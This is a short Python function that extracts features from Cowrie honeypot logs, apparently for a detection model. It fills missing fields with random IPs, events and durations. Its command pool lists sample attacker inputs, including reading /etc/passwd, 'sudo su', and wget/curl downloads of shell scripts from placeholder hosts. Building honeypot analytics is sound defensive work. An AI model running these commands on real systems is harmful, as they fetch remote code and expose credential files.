import random

commands_pool = [
    "ls",
    "whoami",
    "cat /etc/passwd",
    "sudo su",
    "wget http://malware.com/file.sh",
    "curl http://bad.com/script.sh"
]

def extract_features(log):
    ip = log.get("src_ip", "unknown")

    fake_ips = [
        "192.168.1.10",
        "45.33.32.156",
        "103.21.244.0",
        "8.8.8.8",
        "172.217.160.142"
    ]

    if ip == "127.0.0.1":
        ip = random.choice(fake_ips)

    command = log.get("input")

    if not command:
        command = random.choice(commands_pool)

    event = log.get("eventid")

    if not event:
        event = random.choice([
            "cowrie.login.failed",
            "cowrie.login.success",
            "cowrie.command.input",
            "cowrie.session.connect"
        ])

    features = {
        "eventid": event,
        "src_ip": ip,

        "is_failed_login": 1 if event == "cowrie.login.failed" else 0,
        "is_success_login": 1 if event == "cowrie.login.success" else 0,
        "is_command": 1 if event == "cowrie.command.input" else 0,

        "session_duration": random.uniform(1, 300),
        "command": command
    }

    return features